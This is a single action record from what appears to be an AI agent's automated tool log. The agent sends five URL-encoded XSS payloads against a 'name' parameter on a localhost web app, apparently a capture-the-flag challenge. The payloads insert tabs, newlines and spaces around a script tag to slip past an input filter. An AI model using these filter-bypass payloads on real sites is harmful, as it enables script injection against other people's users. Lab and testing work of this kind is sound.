# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":5,"packet":"GET /page?name={{params(payload)}} HTTP/1.1\r\nHost: 127.0.0.1:32816\r\n\r\n","regexp-match":"solution-text'\u003e([^\u003c]{0,150})","variables":{"payload":["%3C%09script%3Ealert('XSS')%3C/script%3E","%3C%0ascript%3Ealert('XSS')%3C/script%3E","%3C%0dscript%3Ealert('XSS')%3C/script%3E","%3C script%3Ealert('XSS')%3C/script%3E","%3Cscript%09%3Ealert('XSS')%3C/script%3E"]}},"identifier":"xss_whitespace_bypass"}
```

